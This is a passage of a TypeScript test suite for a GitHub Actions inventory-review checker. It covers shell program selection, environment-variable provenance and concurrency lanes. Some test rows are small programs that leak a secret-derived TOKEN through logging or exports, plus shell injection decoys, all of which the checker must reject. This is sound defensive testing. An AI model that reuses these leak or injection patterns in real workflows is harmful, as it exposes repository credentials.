  { name: 'printf ordinary length modifier', command: 'printf %ld 2', allowed: true },
  { name: 'printf unmodeled date terminator', command: 'printf "%(%Y)X" -1', allowed: false },
  { name: 'printf incomplete date conversion', command: 'printf "%(%Y" -1', allowed: false },
  { name: 'pure empty test', command: 'test', allowed: true },
  { name: 'test operator spelling as one string', command: 'test -v', allowed: true },
  { name: 'pure negated unary test', command: 'test ! -n literal', allowed: true },
  { name: 'test literal terminal descriptor', command: 'test -t 1', allowed: true },
  { name: 'test unbound terminal descriptor expression', command: 'test -t 1+1', allowed: false },
  { name: 'bracket missing terminator', command: '[ literal', allowed: false },
  { name: 'pure empty bracket test', command: '[ ]', allowed: true },
  { name: 'test unmodeled compound form', command: 'test a -a b -a c', allowed: false },
  { name: 'test arithmetic expression is not an integer witness', command: 'test 1+1 -eq 2', allowed: false },
  { name: 'pure file identity test', command: 'test a.js -ef b.js', allowed: true },
  { name: 'legacy environment output commands explicitly disabled', command: 'echo harmless', values: { ACTIONS_ALLOW_UNSECURE_COMMANDS: 'false' }, allowed: true },
  { name: 'legacy environment output setting unresolved', command: 'echo harmless', values: { ACTIONS_ALLOW_UNSECURE_COMMANDS: 'unmodeled' }, allowed: false },
  { name: 'unused shell-owned declaration is not read authority', command: 'echo harmless', values: { UID: 'claimed' }, allowed: true },
  { name: 'ordinary custom BASH-prefixed input', command: 'printf %s "$BASH_LABEL"', values: { BASH_LABEL: 'bound' }, allowed: true },
  { name: 'explicit literal token remains a bound input', command: 'printf %s "$GITHUB_TOKEN"', values: { GITHUB_TOKEN: 'fixture-literal' }, allowed: true },
])('publisher-inventory-C27: review-2eb builtin state and effective environment, $name', async row => {
  const f = shellSelectionFixture(row.command + '; node "$GITHUB_ACTION_PATH/$TARGET"', 'a.js', { TARGET: 'a.js', ...row.values });
  f.files.set('action/0', 'module.exports = "UNREVIEWED_ZERO";\n');
  const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
  f.observed.tree = f.document.destination.tree = tree;
  for (const unit of f.document.units) unit.tree = tree;
  f.seal();
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each([{ name: '_', allowed: false }, { name: 'UID', allowed: false }, { name: 'MODE', allowed: true }])(
  'publisher-inventory-C30: review-2eb shell child preserves only an effective Node input, $name', async ({ name, allowed }) => {
    const f = shellSelectionFixture('node "$GITHUB_ACTION_PATH/a.js"', 'a.js', { [name]: 'claimed' });
    const content = `module.exports = process.env.${name};\n`;
    f.files.set('action/a.js', content);
    const tree = f.retain(f.files); f.commits.set(f.proposal.destination.head, tree);
    f.observed.tree = f.document.destination.tree = tree;
    for (const unit of f.document.units) unit.tree = tree;
    Object.assign(f.document.units.find(unit => unit.id === 'reviewed')!, { blob: blob(content), contentSha256: hash(content) });
    f.seal();
    if (allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });
it('publisher-inventory-C30: review-2eb a direct Node input does not inherit shell variable rules', async () => {
  const f = nodeAction('module.exports = process.env.UID;', undefined, 'env: { UID: claimed }\n');
  bindRootEnvironment(f, { UID: 'claimed' });
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
it.each([{ value: 'true', allowed: false }, { value: 'false', allowed: true }])(
  'publisher-inventory-C30: review-2eb Node shares the legacy output-channel fence, $value', async ({ value, allowed }) => {
    const env = { ACTIONS_ALLOW_UNSECURE_COMMANDS: value };
    const f = nodeAction('module.exports = 1;', undefined, `env: ${JSON.stringify(env)}\n`);
    bindRootEnvironment(f, env);
    if (allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });

it.each<{ name: string; command: string; path?: string; values?: Record<string, string>; workspace?: boolean; allowed: boolean }>([
  { name: 'literal marker', command: 'node __COPILOT_BOUND_ACTION_PATH__/a.js', allowed: false },
  { name: 'concatenated marker', command: 'node "__COPILOT_""BOUND_ACTION_PATH__/a.js"', allowed: false },
  { name: 'bound literal marker', command: 'node "$TARGET/a.js"', values: { TARGET: '__COPILOT_BOUND_ACTION_PATH__' }, allowed: false },
  { name: 'literal left-world name', command: 'node __COPILOT_BOUND_ACTION_PATH_LEFT__/a.js', allowed: false },
  { name: 'literal right-world name', command: 'node "__COPILOT BOUND ACTION PATH RIGHT__/a.js"', allowed: false },
  { name: 'genuine quoted environment path', command: 'node "$GITHUB_ACTION_PATH/a.js"', allowed: true },
  { name: 'genuine quoted expression path', command: 'node "${{ github.action_path }}/a.js"', allowed: true },
  { name: 'unquoted environment lacks a runtime path witness', command: 'node $GITHUB_ACTION_PATH/a.js', allowed: false },
  { name: 'unquoted expression lacks a runtime path witness', command: 'node ${{ github.action_path }}/a.js', allowed: false },
  { name: 'genuine path with marker-named subdirectory', command: 'node "$GITHUB_ACTION_PATH/__COPILOT_BOUND_ACTION_PATH__/a.js"', path: '__COPILOT_BOUND_ACTION_PATH__/a.js', allowed: true },
  { name: 'genuine Action path with a bound checkout present', command: 'node "$GITHUB_ACTION_PATH/a.js"', path: 'action/a.js', workspace: true, allowed: true },
  { name: 'literal marker with actual workspace binding', command: 'node __COPILOT_BOUND_ACTION_PATH__/a.js', path: '__COPILOT_BOUND_ACTION_PATH__/a.js', workspace: true, allowed: true },
  { name: 'bound literal marker with actual workspace binding', command: 'node "$TARGET/a.js"', values: { TARGET: '__COPILOT_BOUND_ACTION_PATH__' }, path: '__COPILOT_BOUND_ACTION_PATH__/a.js', workspace: true, allowed: true },
  { name: 'concatenated marker with actual workspace binding', command: 'node "__COPILOT_""BOUND_ACTION_PATH__/a.js"', path: '__COPILOT_BOUND_ACTION_PATH__/a.js', workspace: true, allowed: true },
])('publisher-inventory-C27: review-ae3-origin preserves actual callee provenance, $name', async row => {
  const f = shellSelectionFixture(row.command, row.path ?? 'a.js', row.values, row.workspace);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each<{ name: string; command: string; path: string; values?: Record<string, string>; allowed: boolean }>([
  { name: 'reported literal positional decoy', command: 'node "$GITHUB_ACTION_PATH/$1"', path: '$1', allowed: false },
  ...['1', '@', '*', '#', '?', '$', '!', '-', '0', '10'].map(parameter => ({
    name: `unbound special parameter ${parameter}`, command: `node "$GITHUB_ACTION_PATH/a$${parameter}.js"`, path: 'a.js', allowed: false,
  })),
  { name: 'positional suffix only', command: 'node "$GITHUB_ACTION_PATH/$1.js"', path: '.js', allowed: false },
  { name: 'unquoted split decoy', command: 'node "$GITHUB_ACTION_PATH/"$TARGET', path: 'a b.js', values: { TARGET: 'a b.js' }, allowed: false },
  { name: 'unquoted split actual first argument', command: 'node "$GITHUB_ACTION_PATH/"$TARGET', path: 'a', values: { TARGET: 'a b.js' }, allowed: true },
  ...['a*.js', 'a?.js', 'a[12].js'].map(value => ({ name: `unquoted expansion glob ${value}`,
    command: 'node "$GITHUB_ACTION_PATH/"$TARGET', path: value, values: { TARGET: value }, allowed: false })),
  { name: 'literal bracket glob', command: 'node "$GITHUB_ACTION_PATH/"a[12].js', path: 'a[12].js', allowed: false },
  { name: 'literal brace expansion', command: 'node "$GITHUB_ACTION_PATH/"{a,b}.js', path: '{a,b}.js', allowed: false },
  { name: 'embedded hash misread as comment', command: 'node "$GITHUB_ACTION_PATH/"a#b.js', path: 'a', allowed: false },
  { name: 'unterminated double quote', command: 'node "$GITHUB_ACTION_PATH/a.js', path: 'a.js', allowed: false },
  { name: 'quoted literal positional name', command: 'node "$GITHUB_ACTION_PATH/"\'$1\'', path: '$1', allowed: true },
  { name: 'escaped literal positional name', command: 'node "$GITHUB_ACTION_PATH/\\$1"', path: '$1', allowed: true },
  { name: 'quoted literal unknown name', command: 'node "$GITHUB_ACTION_PATH/"\'$UNBOUND\'', path: '$UNBOUND', allowed: true },
  { name: 'escaped literal unknown name', command: 'node "$GITHUB_ACTION_PATH/\\$UNBOUND"', path: '$UNBOUND', allowed: true },
  { name: 'actual unbound named expansion', command: 'node "$GITHUB_ACTION_PATH/a$UNBOUND.js"', path: 'a.js', allowed: false },
  { name: 'quoted bound spaces', command: 'node "$GITHUB_ACTION_PATH/$TARGET"', path: 'a b.js', values: { TARGET: 'a b.js' }, allowed: true },
  { name: 'quoted bound wildcard', command: 'node "$GITHUB_ACTION_PATH/$TARGET"', path: 'a*.js', values: { TARGET: 'a*.js' }, allowed: true },
  { name: 'quoted literal bracket filename', command: 'node "$GITHUB_ACTION_PATH/a[12].js"', path: 'a[12].js', allowed: true },
  { name: 'quoted literal brace filename', command: 'node "$GITHUB_ACTION_PATH/{a,b}.js"', path: '{a,b}.js', allowed: true },
  { name: 'quoted literal hash filename', command: 'node "$GITHUB_ACTION_PATH/a#b.js"', path: 'a#b.js', allowed: true },
  { name: 'comment with inert unknown expansion', command: 'node "$GITHUB_ACTION_PATH/a.js" # $UNBOUND', path: 'a.js', allowed: true },
  { name: 'unquoted bound simple filename', command: 'node "$GITHUB_ACTION_PATH/"$TARGET', path: 'a.js', values: { TARGET: 'a.js' }, allowed: true },
  { name: 'quoted bare dollar filename', command: 'node "$GITHUB_ACTION_PATH/a$.js"', path: 'a$.js', allowed: true },
  { name: 'edge quoted dollar at word end', command: 'node "$GITHUB_ACTION_PATH/a$"', path: 'a$', allowed: true },
  { name: 'edge quoted dollar before literal apostrophe', command: 'node "$GITHUB_ACTION_PATH/a$\'name.js"', path: "a$'name.js", allowed: true },
  { name: 'quoted literal special name', command: 'node "$GITHUB_ACTION_PATH/"\'$@\'', path: '$@', allowed: true },
  { name: 'bound value is not recursively expanded', command: 'node "$GITHUB_ACTION_PATH/$TARGET"', path: 'a$UNBOUND.js', values: { TARGET: 'a$UNBOUND.js' }, allowed: true },
  { name: 'empty unquoted word removed before program', command: 'node $TARGET "$GITHUB_ACTION_PATH/a.js"', path: 'a.js', values: { TARGET: '' }, allowed: true },
])('publisher-inventory-C27: review-ae3 shell program selection, $name', async row => {
  const f = shellSelectionFixture(row.command, row.path, row.values);
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each(['IFS', 'BASHOPTS'])('publisher-inventory-C27: review-ae3 edge parser runtime setting %s is not default context', async name => {
  const f = shellSelectionFixture('node "$GITHUB_ACTION_PATH/a.js"', 'a.js', { [name]: 'controlled' });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

it.each([
  { name: 'workflow producer with unguarded sibling', producer: true, root: false, sibling: false, writer: false, allowed: false },
  { name: 'workflow producer with guarded sibling', producer: true, root: false, sibling: true, writer: false, allowed: true },
  { name: 'foreign writer with shared root lane', producer: true, root: true, sibling: false, writer: true, allowed: false },
  { name: 'wholly non-producing workflow without lanes', producer: false, root: false, sibling: false, writer: false, allowed: true },
])('publisher-inventory-C34: review-ae3 workflow-scoped producer contract: $name', async row => {
  const lane = { group: 'copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}', queue: 'max', 'cancel-in-progress': false };
  const workflow = 'on: push\n' + (row.root ? `concurrency: ${JSON.stringify(lane)}\n` : '') + 'jobs:\n  inspect:\n'
    + (row.producer ? `    concurrency: ${JSON.stringify(lane)}\n` : '')
    + `    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n  auxiliary:\n`
    + (row.sibling ? `    concurrency: ${JSON.stringify(lane)}\n` : '')
    + '    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow, programs: [
    { id: 'action', path: 'action/action.yml', kind: 'action', content: 'runs: {using: node24, main: main.js}\n' },
    { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: row.writer
      ? 'client.issues.updateComment({body: "<!-- copilot:bugbot-status -->"});\n' : 'module.exports = "NON_PRODUCER";\n' },
    { id: 'auxiliary', path: workflowPath, kind: 'shell-program', content: workflow },
  ], edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' },
    { from: 'workflow-ci', to: 'auxiliary', role: 'run:auxiliary:1' }] });
  f.document.workflows[0].disposition = row.producer ? 'serialized-producer' : 'non-producer';
  f.document.units.find(unit => unit.id === 'auxiliary')!.behavior = 'Reviewed non-writer sibling: this freeform description grants no per-job authority.';
  f.seal();
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});

function symbolicNodeFixture(program: string, definition: string, channel: 'env' | 'input' = 'env') {
  const values = channel === 'env' ? { TOKEN: definition } : {};
  const workflow = `on: push\nenv: ${JSON.stringify(values)}\njobs:\n  inspect:\n    steps:\n`
    + `      - uses: owner/project/action@${'1'.repeat(40)}\n`
    + (channel === 'input' ? `        with: ${JSON.stringify({ token: definition })}\n` : '');
  const f = fixture({ workflow, programs: [
    { id: 'action', path: 'action/action.yml', kind: 'action',
      content: 'inputs:\n  token:\n    description: Credential\nruns:\n  using: node24\n  main: main.js\n' },
    { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: program },
  ], edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }] });
  if (channel === 'env') bindRootEnvironment(f, values);
  else {
    const source = f.document.units.find(unit => unit.id === 'workflow-ci')!;
    const anchor = { workflow: workflowPath, job: 'inspect', step: 1, input: 'with:token', origin: 'symbolic-secret' as const };
    f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
      kind: 'publisher-inventory-input-source', source: { repositoryId: source.repositoryId, commit: source.commit,
        path: source.path, contentSha256: source.contentSha256 }, definition, effectiveEnvironment: {}, callerInputs: {}, variables: {} }) });
    f.seal();
  }
  return f;
}

it.each([
  { name: 'direct branch', program: 'if (process.env.TOKEN) module.exports = "selected";', allowed: false },
  { name: 'alias branch', program: 'const token = process.env.TOKEN; if (token) module.exports = "selected";', allowed: false },
  { name: 'captured alias', program: 'const token = process.env.TOKEN; const choose = () => token; module.exports = choose();', allowed: false },
  { name: 'function selector', program: 'const choose = token => token ? "a" : "b"; module.exports = choose(process.env.TOKEN);', allowed: false },
  { name: 'raw output', program: 'console.log(process.env.TOKEN);', allowed: false },
  { name: 'exported output', program: 'module.exports = process.env.TOKEN;', allowed: false },
  { name: 'ESM exported binding', program: 'export const token = process.env.TOKEN;', allowed: false },
  { name: 'object output', program: 'module.exports = { token: process.env.TOKEN };', allowed: false },
  { name: 'template output', program: 'module.exports = `prefix${process.env.TOKEN}`;', allowed: false },
  { name: 'unmodeled credential call', program: 'authenticate(process.env.TOKEN);', allowed: false },
  { name: 'computed key read used for output', program: 'module.exports = process.env["TOKEN"];', allowed: false },
  { name: 'logical selector', program: 'module.exports = process.env.TOKEN && "selected";', allowed: false },
  { name: 'mutable alias selector', program: 'let token = process.env.TOKEN; if (token) module.exports = "selected";', allowed: false },
  { name: 'discarded read', program: 'process.env.TOKEN; module.exports = "public";', allowed: true },
  { name: 'void read', program: 'void process.env.TOKEN; module.exports = "public";', allowed: true },
  { name: 'unread constant', program: 'const credential = process.env.TOKEN; module.exports = "public";', allowed: true },
  { name: 'unread mutable local', program: 'let token = process.env.TOKEN; module.exports = "public";', allowed: true },
  { name: 'shadowed local name', program: 'const token = process.env.TOKEN; function echo(token) { return token; } module.exports = echo("public");', allowed: true },
  { name: 'inert source spelling', program: 'const text = "process.env.TOKEN"; module.exports = "public";', allowed: true },
  { name: 'source-bound literal selector', definition: 'literal', program: 'if (process.env.TOKEN) module.exports = "public";', allowed: true },
  { name: 'inert Secret-like literal selector', definition: 'secrets.PAT', program: 'if (process.env.TOKEN) module.exports = "public";', allowed: true },
  { name: 'projected input selector', channel: 'input', program: 'if (process.env.INPUT_TOKEN) module.exports = "selected";', allowed: false },
  { name: 'projected input discarded read', channel: 'input', program: 'const unused = process.env.INPUT_TOKEN; module.exports = "public";', allowed: true },
] as const)('publisher-inventory-C30: symbolic Node credential flow remains closed: $name', async row => {
  const definition = ('definition' in row ? row.definition : undefined) ?? '${{ secrets.PAT }}';
  const channel = ('channel' in row ? row.channel : undefined) ?? 'env';
  const f = symbolicNodeFixture(row.program, definition, channel);
  if (row.allowed) {
    await expect(f.inspect()).resolves.toHaveProperty('approvals');
    for (const credential of ['controlled-first-credential', 'controlled-second-credential']) {
      const value = definition.includes('${{') ? credential : definition;
      const state = { module: { exports: undefined as unknown }, process: { env: { TOKEN: value, INPUT_TOKEN: value } } };
      runInNewContext(row.program, state); expect(state.module.exports).toBe('public');
      expect(JSON.stringify(f.document)).not.toContain(credential);
    }
  } else {
    await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET ') && !route.includes('/secrets'))).toBe(true);
});
it.each([
  'const [unused, selected] = process.env.TOKEN; module.exports = selected;',
  'const { length: unused, 0: selected } = process.env.TOKEN; module.exports = selected;',
])('publisher-inventory-C30: symbolic Node destructuring cannot hide a consumed binding: %s', async program => {
  const f = symbolicNodeFixture(program, '${{ secrets.PAT }}');
  await expect(f.inspect()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});

it.each([
  'module.exports = process.env.GITHUB_EVENT_NAME;',
  'module.exports = process.env["MODE"];',
  'const name = "MODE"; module.exports = process.env[name];',
  'const values = process.env; module.exports = values.MODE;',
  'const { MODE } = process.env; module.exports = MODE;',
  'module.exports = Object.keys(process.env);',
  'const values = { ...process.env }; module.exports = values.MODE;',
])('publisher-inventory-C30: ambient Node inputs cannot inherit an independent approval: %s', async program => {
  const f = nodeAction(program);
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
});
it.each(['GITHUB_EVENT_NAME', 'RUNNER_OS', 'ACTIONS_RUNTIME_TOKEN', 'STATE_selected', 'NODE_ICU_DATA'])(
  'publisher-inventory-C30: a YAML claim cannot bind provider/runtime channel %s', async name => {
    const env = { [name]: 'claimed' }, f = nodeAction(`module.exports = process.env[${JSON.stringify(name)}];`, undefined,
      `env: ${JSON.stringify(env)}\n`);
    bindRootEnvironment(f, env);
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  });
it.each(['process.env.MODE', 'process["env"]["MODE"]', 'process.env?.MODE'])(
  'publisher-inventory-C30: a literal effective environment read remains admissible: %s', async expression => {
    const f = nodeAction(`module.exports = ${expression};`, undefined, 'env: { MODE: reviewed }\n');
    bindRootEnvironment(f, { MODE: 'reviewed' });
    await expect(f.inspectComplete()).resolves.toMatchObject({ inspection: { installation: { inventoryReview: { approvals: [{ actorId: 17 }] } } } });
    f.document.inputs[0].sourceFingerprint = '0'.repeat(64); f.seal();
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'binding-mismatch' });
  });
it('publisher-inventory-C27: a local process binding and inert env spelling do not read the runner', async () => {
  const f = nodeAction('function read(process) { return process.env.MODE; } module.exports = read({env: {MODE: "local"}}) + "process.env.UNBOUND";');
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
it('publisher-inventory-C30: a declared absent Node input is the runner empty string rather than ambient state', async () => {
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: 'inputs:\n  mode:\n    description: Optional\nruns: { using: node24, main: main.js }\n' },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'module.exports = process.env.INPUT_MODE;' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }] });
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  expect(f.document.inputs).toEqual([]); // Immutable manifest + complete caller map bind the absence.
});
it.each(['pre', 'post'] as const)('publisher-inventory-C28: %s conditions reject unbound runtime selectors and preserve status conditions', async role => {
  for (const expression of ['always()', "github.event_name == 'push'"]) {
    const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
      programs: [{ id: 'action', path: 'action/action.yml', kind: 'action', content: `runs:\n  using: node24\n  main: main.js\n  ${role}: hook.js\n  ${role}-if: ${JSON.stringify(expression)}\n` },
        { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'module.exports = 1;' },
        { id: 'hook', path: 'action/hook.js', kind: 'node-entrypoint', content: 'module.exports = 2;' }],
      edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'main', role: 'main' }, { from: 'action', to: 'hook', role }] });
    if (expression === 'always()') await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
    else await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  }
});
it('publisher-inventory-C30: a composite Node child does not acquire implicit INPUT projection', async () => {
  const action = 'inputs:\n  mode:\n    description: Optional\nruns:\n  using: composite\n  steps:\n    - run: node "${{ github.action_path }}/main.js"\n';
  const f = fixture({ workflow: `on: push\njobs:\n  inspect:\n    steps:\n      - uses: owner/project/action@${'1'.repeat(40)}\n`,
    programs: [{ id: 'action', path: 'action/action.yml', kind: 'composite-action', content: action },
      { id: 'shell', path: 'action/action.yml', kind: 'shell-program', content: action },
      { id: 'main', path: 'action/main.js', kind: 'node-entrypoint', content: 'module.exports = process.env.INPUT_MODE;' }],
    edges: [{ from: 'workflow-ci', to: 'action', role: 'uses:inspect:1' }, { from: 'action', to: 'shell', role: 'run:composite:1' },
      { from: 'shell', to: 'main', role: 'program:1' }] });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
});

it.each([
  { name: 'secret through supported job env', definition: '${{ secrets.PAT }}', expression: "env.TOKEN != ''", allowed: false },
  { name: 'secret through bracket selector', definition: '${{ secrets.PAT }}', expression: "env['TOKEN'] != ''", allowed: false },
  { name: 'unsupported direct secret', definition: 'literal', expression: "secrets.PAT != ''", allowed: false },
  { name: 'unbound environment', definition: 'literal', expression: "env.MISSING != ''", allowed: false },
  { name: 'runtime event context', definition: 'literal', expression: "github.event_name == 'push'", allowed: false },
  { name: 'job output context', definition: 'literal', expression: "needs.other.outputs.selected == 'yes'", allowed: false },
  { name: 'bound literal', definition: 'literal', expression: "env.TOKEN == 'literal'", allowed: true },
  { name: 'case-insensitive context key', definition: 'literal', expression: "ENV.token == 'literal'", allowed: true },
  { name: 'inert secret spelling', definition: 'secrets.PAT', expression: "env.TOKEN == 'secrets.PAT'", allowed: true },
  { name: 'fixed destination identity', definition: 'literal', expression: "github.repository_id != 0 && github.repository != ''", allowed: true },
  { name: 'status and literals', definition: 'literal', expression: "success() && contains('secrets.PAT', 'PAT')", allowed: true },
])('publisher-inventory-C30: condition input closure, $name', async row => {
  // This env-to-step condition is supported provider syntax; no Secret value is fetched.
  const env = { TOKEN: row.definition };
  const workflow = `on: push\njobs:\n  inspect:\n    env: ${JSON.stringify(env)}\n    steps:\n      - if: ${JSON.stringify(row.expression)}\n        run: printf reviewed\n`;
  const f = fixture({ workflow }), unit = f.document.units.find(u => u.id === 'workflow-ci')!;
  const anchor = { workflow: workflowPath, job: 'inspect', step: 0, input: 'env:TOKEN',
    origin: row.definition.startsWith('${{') ? 'symbolic-secret' as const : 'job-env' as const };
  f.document.inputs.push({ id: publisherInventorySha256(anchor), ...anchor, sourceFingerprint: publisherInventorySha256({
    kind: 'publisher-inventory-input-source', source: { repositoryId: unit.repositoryId, commit: unit.commit,
      path: unit.path, contentSha256: unit.contentSha256 }, definition: row.definition, effectiveEnvironment: env, callerInputs: {}, variables: {} }) });
  f.seal();
  if (row.allowed) await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  else {
    await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
    expect(f.request.mock.calls.some(([r]) => r.endsWith('/reviews'))).toBe(false);
  }
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET ') && !/secrets/.test(route))).toBe(true);
});

const sharedLane = { group: 'copilot-bugbot-status-${{ github.repository_id }}-${{ inputs.pull_number }}', queue: 'max', 'cancel-in-progress': false };
it.each([
  { scope: 'workflow', cancel: true, queue: 'max', reject: true },
  { scope: 'job', cancel: true, queue: 'max', reject: true },
  { scope: 'workflow', cancel: false, queue: 'single', reject: true },
  { scope: 'job', cancel: false, queue: 'max', reject: false },
] as const)('publisher-inventory-C34: non-producer $scope reserved lane cannot cancel publisher, $cancel/$queue', async row => {
  const policy = { ...sharedLane, queue: row.queue, 'cancel-in-progress': row.cancel };
  const workflow = 'on: pull_request\n' + (row.scope === 'workflow' ? `concurrency: ${JSON.stringify(policy)}\n` : '')
    + 'jobs:\n  inspect:\n' + (row.scope === 'job' ? `    concurrency: ${JSON.stringify(policy)}\n` : '')
    + '    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow }); f.document.workflows[0].disposition = 'non-producer'; f.seal();
  if (row.reject) await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'incompatible-producer' });
  else await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it.each([
  { name: 'formatted reserved group', group: "${{ format('copilot-bugbot-status-{0}-{1}', github.repository_id, github.event.pull_request.number) }}", reason: 'incompatible-producer' },
  { name: 'case-folded reserved group', group: sharedLane.group.toUpperCase(), reason: 'incompatible-producer' },
  { name: 'unproved dynamic group', group: '${{ github.ref }}', reason: 'unresolved-closure' },
  { name: 'disjoint literal prefix', group: 'auxiliary-${{ github.ref }}', reason: undefined },
] as const)('publisher-inventory-C34: $name cannot bypass reserved-lane preservation', async row => {
  const workflow = `on: pull_request\nconcurrency: ${JSON.stringify({ group: row.group, queue: 'single', 'cancel-in-progress': true })}\n`
    + 'jobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow }); f.document.workflows[0].disposition = 'non-producer'; f.seal();
  if (row.reason) await expect(f.inspectComplete()).rejects.toMatchObject({ reason: row.reason });
  else await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
  expect(f.request.mock.calls.every(([route]) => route.startsWith('GET '))).toBe(true);
});
it('publisher-inventory-C34: a preserving formatted reserved lane is admitted for a claimed producer', async () => {
  const group = "${{ format('copilot-bugbot-status-{0}-{1}', github.repository_id, github.event.pull_request.number) }}";
  const workflow = `on: pull_request\nconcurrency: ${JSON.stringify({ group, queue: 'max', 'cancel-in-progress': false })}\n`
    + 'jobs:\n  inspect:\n    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow }); f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
it('publisher-inventory-C64: shell-line expansion is bounded before synthetic copies are allocated', async () => {
  const workflow = 'on: push\njobs:\n  inspect:\n    steps:\n      - run: |\n'
    + Array.from({ length: SETUP_PUBLISHER_INVENTORY_LIMITS.workVisits + 1 }, () => '          printf reviewed\n').join('')
    + '        shell: bash\n';
  const f = fixture({ workflow });
  await expect(f.inspectComplete()).rejects.toMatchObject({ reason: 'unresolved-closure' });
  expect(f.request.mock.calls.some(([route]) => route.endsWith('/reviews'))).toBe(false);
});
it.each(['workflow', 'job'] as const)('publisher-inventory-C34: a shared %s lane preserves the documented cancellation default', async scope => {
  const policy = { group: sharedLane.group, queue: sharedLane.queue };
  const workflow = 'on: pull_request\n' + (scope === 'workflow' ? `concurrency: ${JSON.stringify(policy)}\n` : '')
    + 'jobs:\n  inspect:\n' + (scope === 'job' ? `    concurrency: ${JSON.stringify(policy)}\n` : '') + '    steps:\n      - run: printf reviewed\n';
  const f = fixture({ workflow }); f.document.workflows[0].disposition = 'serialized-producer'; f.seal();
  await expect(f.inspectComplete()).resolves.toHaveProperty('inspection.installation.inventoryReview.approvals');
});
it.each([
  { name: 'pending job dropped', job: { group: 'auxiliary', queue: 'single', 'cancel-in-progress': false }, allowed: false },
